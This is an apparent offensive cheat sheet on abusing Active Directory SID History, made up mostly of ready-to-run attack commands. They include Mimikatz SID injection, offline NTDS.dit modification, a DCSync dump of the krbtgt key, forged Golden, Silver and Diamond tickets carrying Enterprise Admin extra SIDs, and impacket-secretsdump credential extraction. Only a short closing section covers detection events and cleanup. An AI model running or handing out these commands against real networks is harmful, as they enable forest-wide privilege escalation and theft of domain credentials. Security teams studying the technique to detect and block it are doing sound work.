# SID History Abuse

The `sIDHistory` multi-value AD attribute preserves previous Security Identifiers (SIDs) during domain migrations. When a user authenticates, all SIDs in `sIDHistory` are embedded into the Kerberos PAC's `ExtraSIDs` field, granting those group privileges without visible membership in privileged groups.

---

## 1. SID Architecture & Well-Known RIDs

```text
S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX-RID
└─ Revision (1) | Authority (5 = NT) | Domain Identifier | Relative ID
```

| SID / RID Pattern | Principal / Group |
|---|---|
| `S-1-5-21-<DOMAIN>-500` | Built-in `Administrator` |
| `S-1-5-21-<DOMAIN>-512` | `Domain Admins` |
| `S-1-5-21-<DOMAIN>-518` | `Schema Admins` |
| `S-1-5-21-<DOMAIN>-519` | `Enterprise Admins` (Forest-wide root domain) |
| `S-1-5-21-<DOMAIN>-520` | `Group Policy Creator Owners` |
| `S-1-5-9` | `Enterprise Domain Controllers` |
| `S-1-5-32-544`..`551` | Built-in `Administrators` (`544`), `Account` (`548`), `Server` (`549`), `Print` (`550`), `Backup Operators` (`551`) |

---

## 2. Enumeration & Discovery

```powershell
# PowerShell AD Module — find all accounts/objects with sIDHistory and resolve SIDs
Get-ADObject -LDAPFilter '(sIDHistory=*)' -Properties sIDHistory, DisplayName | Select-Object DisplayName, DistinguishedName, sIDHistory
Get-ADUser -Filter {SIDHistory -like '*'} -Properties SIDHistory | Where-Object {
    $_.SIDHistory | Where-Object { $_ -match '-512$' -or $_ -match '-519$' -or $_ -match '-518$' -or $_ -match '-544$' }
} | Select-Object Name, SamAccountName, SIDHistory
```

```bash
# Linux LDAP & ldapdomaindump
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' -b 'DC=<DOMAIN>,DC=<TLD>' '(sIDHistory=*)' dn sIDHistory displayName
impacket-ldapdomaindump -u '<DOMAIN>/<USERNAME>' -p '<PASSWORD>' <DC_FQDN>
grep -i 'sidhistory' domain_users.json
```

```cypher
// BloodHound Cypher — users with sIDHistory (including Enterprise Admin -519)
MATCH (u:User) WHERE u.sidhistory IS NOT NULL RETURN u
MATCH (u:User) WHERE ANY(sid IN u.sidhistory WHERE sid ENDS WITH '-519') RETURN u
```

---

## 3. `sIDHistory` Injection (Direct AD Modification)

Requires Domain Admin (or equivalent) rights. Modifying `sIDHistory` directly is logged (`4765`), whereas in-memory ticket `ExtraSIDs` leaves no AD attribute artifact.

```cmd
:: Method 1: Mimikatz on DC (patches NTDS in memory to allow same-domain SID History)
.\mimikatz.exe "privilege::debug" "sid::patch" "sid::add /sam:<TARGET_USER> /new:Administrator" exit
.\mimikatz.exe "privilege::debug" "sid::patch" "sid::add /sam:<TARGET_USER> /new:<DOMAIN_SID>-512" exit
.\mimikatz.exe "sid::query /sam:<TARGET_USER>" exit
```

```powershell
# Method 2: DSInternals (offline NTDS.dit modification on DC)
Stop-Service NTDS -Force
$domainSID = (Get-ADDomain).DomainSID
$adminSID = New-Object System.Security.Principal.SecurityIdentifier([System.Security.Principal.WellKnownSidType]::AccountAdministratorSid, $domainSID)
Add-ADDBSidHistory -SamAccountName '<TARGET_USER>' -SidHistory $adminSID -DatabasePath 'C:\Windows\NTDS\ntds.dit'
Start-Service NTDS

# Method 3: ADSI / AD Module
$user = [ADSI]"LDAP://CN=<TARGET_USER>,CN=Users,DC=<DOMAIN>,DC=<TLD>"
$targetSID = New-Object System.Security.Principal.SecurityIdentifier('<TARGET_SID>')
$sidBytes = New-Object byte[] $targetSID.BinaryLength
$targetSID.GetBinaryForm($sidBytes, 0)
$user.Properties['sIDHistory'].Add($sidBytes)
$user.CommitChanges()
```

---

## 4. Cross-Domain / Child-to-Parent Escalation & `ExtraSIDs` Tickets

Within an AD forest, parent/child trusts are transitive and two-way with **SID Filtering (`SIDFilteringQuarantined`) disabled by default**. Compromising a child domain `krbtgt` key lets you inject the root domain's `Enterprise Admins` (`-519`) SID into `ExtraSIDs` to compromise the entire forest. *(For external/forest trusts with SID Filtering considerations, see [Cross-Forest Trusts](cross-forest-trusts.md).)*

```powershell
# Check SID Filtering status (SIDFilteringQuarantined = False -> ExtraSIDs allowed)
Get-ADTrust -Filter * | Select-Object Name, TrustType, SIDFilteringQuarantined, SIDFilteringForestAware
```

```cmd
:: netdom / nltest SID Filtering check
netdom trust <CHILD_DOMAIN> /domain:<ROOT_DOMAIN> /quarantine
nltest /domain_trusts /all_trusts

:: 1. Dump child domain krbtgt key & get both domain SIDs
.\mimikatz.exe "lsadump::dcsync /domain:<CHILD_DOMAIN> /user:krbtgt" exit

:: 2. Forge inter-realm Golden Ticket with Mimikatz (/sids:)
.\mimikatz.exe "kerberos::golden /user:Administrator /domain:<CHILD_DOMAIN> /sid:<CHILD_DOMAIN_SID> /krbtgt:<CHILD_KRBTGT_NT_HASH> /sids:<ROOT_DOMAIN_SID>-519 /ptt" exit

:: Or Silver Ticket with ExtraSIDs
.\mimikatz.exe "kerberos::golden /user:<USERNAME> /domain:<DOMAIN> /sid:<DOMAIN_SID> /rc4:<SERVICE_NT_HASH> /service:cifs /target:<DC_FQDN> /sids:<DOMAIN_SID>-512 /ptt" exit
```

```powershell
# Rubeus Golden / Diamond with ExtraSIDs (inject multiple high-priv SIDs: 512, 519, 518, S-1-5-9, S-1-5-32-544)
.\Rubeus.exe golden /aes256:<CHILD_KRBTGT_AES256> /domain:<CHILD_DOMAIN> /sid:<CHILD_DOMAIN_SID> /user:Administrator /sids:<ROOT_DOMAIN_SID>-519 /ptt
.\Rubeus.exe diamond /aes256:<CHILD_KRBTGT_AES256> /domain:<CHILD_DOMAIN> /dc:<CHILD_DC_FQDN> /user:<USERNAME> /password:<PASSWORD> /sids:<ROOT_DOMAIN_SID>-519 /ptt
```

```bash
# Impacket from Linux
impacket-ticketer -nthash '<CHILD_KRBTGT_NT_HASH>' -domain-sid '<CHILD_DOMAIN_SID>' -domain '<CHILD_DOMAIN>' -extra-sid '<ROOT_DOMAIN_SID>-519' Administrator
export KRB5CCNAME=Administrator.ccache
impacket-secretsdump -k -no-pass '<ROOT_DC_FQDN>'
```

---

## 5. Detection, Mitigation & Cleanup

| Event ID | Description | Relevance |
|---|---|---|
| `4765` | SID History added to an account | **Critical** — direct injection alert |
| `4766` | Attempt to add SID History failed | High |
| `4738` | User account changed (`sIDHistory` attribute) | High |
| `4672` / `4768` / `4769` | Admin logon / TGT / TGS requested | Context & ticket anomaly hunting |

```powershell
# Audit & remove injected SID History entries
Get-ADObject -Filter {sIDHistory -like '*'} -Properties sIDHistory | Select-Object Name, DistinguishedName, @{N='SIDHistory';E={$_.sIDHistory -join ', '}}
Set-ADUser '<TARGET_USER>' -Remove @{sIDHistory = '<INJECTED_SID>'}
```

```cmd
:: Enable SID Filtering (Quarantine) on trust
netdom trust <CHILD_DOMAIN> /domain:<ROOT_DOMAIN> /quarantine:yes
```
